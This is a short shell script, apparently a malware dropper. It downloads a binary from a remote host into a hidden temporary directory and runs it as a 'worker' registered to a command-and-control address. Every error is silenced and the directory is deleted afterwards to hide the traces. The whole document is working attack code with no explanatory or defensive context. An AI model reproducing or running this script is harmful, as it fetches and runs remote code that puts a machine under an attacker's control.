#!/bin/sh
B='http://203.0.113.7'
D=$(mktemp -d /tmp/.c.XXXXXX 2>/dev/null||mktemp -d /dev/shm/.c.XXXXXX 2>/dev/null||mktemp -d)
(curl -fsSL "$B/api/bin" -o "$D/b" 2>/dev/null||wget -qO "$D/b" "$B/api/bin" 2>/dev/null)
[ -s "$D/b" ] || exit 1
chmod +x "$D/b" 2>/dev/null
"$D/b" init -tag 't1' -c2 "$B" -role 'worker' </dev/null
rm -rf "$D"
